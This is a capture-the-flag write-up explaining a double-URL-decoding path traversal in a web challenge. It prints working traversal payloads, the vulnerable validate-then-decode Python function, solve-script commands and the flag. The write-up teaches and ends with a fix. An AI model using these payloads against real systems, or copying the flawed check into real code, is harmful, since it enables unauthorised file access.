# Nimbus Internal Docs Write-up

## Challenge Information

- Challenge name: `Nimbus Internal Docs - Kiem tra kho tai lieu`
- Category: Web
- Goal: access internal documents and retrieve the flag from the running service
- Flag: `FCTF{double_decode_path_traversal_3of5}`

## Vulnerability Overview

This challenge is vulnerable to path traversal caused by a double-decoding issue.

The application validates the `asset` parameter before URL-decoding it, but later calls `unquote()` on the same value before opening the file. This allows a double-encoded payload to bypass the filter and eventually become `../secret/flag.txt` at the moment the file is actually accessed.

## Step 1. Exploring the Interface and Endpoints

From the challenge description and the web interface, the main endpoints are:

- `GET /`
- `GET /kb/<slug>`
- `GET /support/tool?asset=<asset_key>`
- `GET /support/raw?asset=<asset_key>`

The `Support Attachment Preview` page mentions:

- only `relative asset key` values are accepted
- `legacy URL-encoded values` are supported

The article `Billing Service Release Note` also contains this line:

```text
Migrated old archive connector to support legacy URL-encoded asset keys.
Security hardening review is still pending for legacy decode compatibility mode.
```

This is a strong hint that the bug is related to URL decoding and unsafe path handling.

## Step 2. Testing Normal Path Traversal

We first try basic traversal payloads:

```text
../flag.txt
..%2fflag.txt
kb/../../flag.txt
```

All of them are blocked with:

```text
blocked by path policy
```

That means the server is checking for traversal patterns such as `..`, but not necessarily at the correct stage of processing.

## Step 3. Bypassing the Filter with Double URL Encoding

The working payload is:

```text
%252e%252e%252fsecret%252fflag.txt
```

Its transformation looks like this:

```text
Original input:
%252e%252e%252fsecret%252fflag.txt

After the first decode:
%2e%2e%2fsecret%2fflag.txt

After the second decode:
../secret/flag.txt
```

What this means:

- the filter inspects a value that has not been fully decoded yet, so it does not see `..`
- by the time `unquote()` is applied inside the application, the payload becomes a real traversal path

If the file access starts from `PUBLIC_DIR = /app/public`, then:

```text
../secret/flag.txt
```

resolves to:

```text
/app/secret/flag.txt
```

## Step 4. Confirming the Bug by Reading the Source Code

Once traversal is available, we can read the application source. For example:

```text
/support/tool?asset=%252e%252e%252fapp.py
```

The relevant code is:

```python
def render_asset_preview(raw_asset: str) -> tuple[int, str]:
    if raw_asset.startswith("/") or ".." in raw_asset:
        return 403, "blocked by path policy"

    decoded_asset = unquote(raw_asset)
    target_path = os.path.join(PUBLIC_DIR, decoded_asset)

    with open(target_path, "r", encoding="utf-8") as handle:
        return 200, handle.read()
```

Analysis:

1. `raw_asset` is validated first
2. `decoded_asset = unquote(raw_asset)` happens afterward
3. the file is opened using the decoded value

This is a classic check-use mismatch:

- one value is checked
- another value is used after decoding

## Step 5. Locating the Flag File

After reading the source, we can continue traversing internal files. In this challenge, the flag is stored at:

```text
../secret/flag.txt
```

The final payload is:

```text
/support/tool?asset=%252e%252e%252fsecret%252fflag.txt
```

The response contains:

```text
FCTF{double_decode_path_traversal_3of5}
```

## Step 6. Exploit Script

The exploit script is available here:

- [solve.py](</d:/ctf/iahn/Nimbus Internal Docs/solve.py>)

The script logs the following steps:

1. parse the gateway
2. explain the double-decoding behavior
3. bootstrap the session through the gateway
4. send the traversal payload
5. parse the preview and extract the flag

Run it with:

```powershell
cd "d:\ctf\iahn\Nimbus Internal Docs"
python solve.py
```

If the token changes:

```powershell
python solve.py --gateway "gateway.sanchoi.iahn.hanoi.vn:30038?fctftoken=..."
```

## Step 7. Why Both `/support/raw` and `/support/tool` Are Vulnerable

Both endpoints call the same helper:

```python
render_asset_preview(asset)
```

So the bug exists in the shared file-handling logic. The only difference is how the result is displayed:

- `/support/raw` returns plain text
- `/support/tool` renders the result inside an HTML template

## Step 8. Root Cause

The issue is not just whether `..` appears in the input, but when the validation happens:

- validate raw input
- decode later
- open the file using the decoded value

When a system supports legacy encoded input, a check like:

```python
".." in raw_asset
```

is not enough.

## Step 9. How to Fix It

A safer approach is:

1. decode exactly once
2. normalize the path
3. convert it to an absolute path
4. verify that the final path still stays inside the allowed directory

For example:

```python
decoded_asset = unquote(raw_asset)
normalized = os.path.normpath(decoded_asset)
target_path = os.path.abspath(os.path.join(PUBLIC_DIR, normalized))
public_root = os.path.abspath(PUBLIC_DIR)

if not target_path.startswith(public_root + os.sep):
    abort(403)
```

Additionally:

- reject absolute paths
- reject alternative path separator tricks
- do not rely on a simple blacklist such as `".." in input`

## Conclusion

This was a fairly classic path traversal challenge, with the main twist being double URL decoding.

The key idea was:

1. notice the clue about `legacy URL-encoded values`
2. suspect a validate-before-decode bug
3. use a double-encoded traversal payload to bypass the filter
4. read internal files and retrieve the flag

Final flag:

```text
FCTF{double_decode_path_traversal_3of5}
```
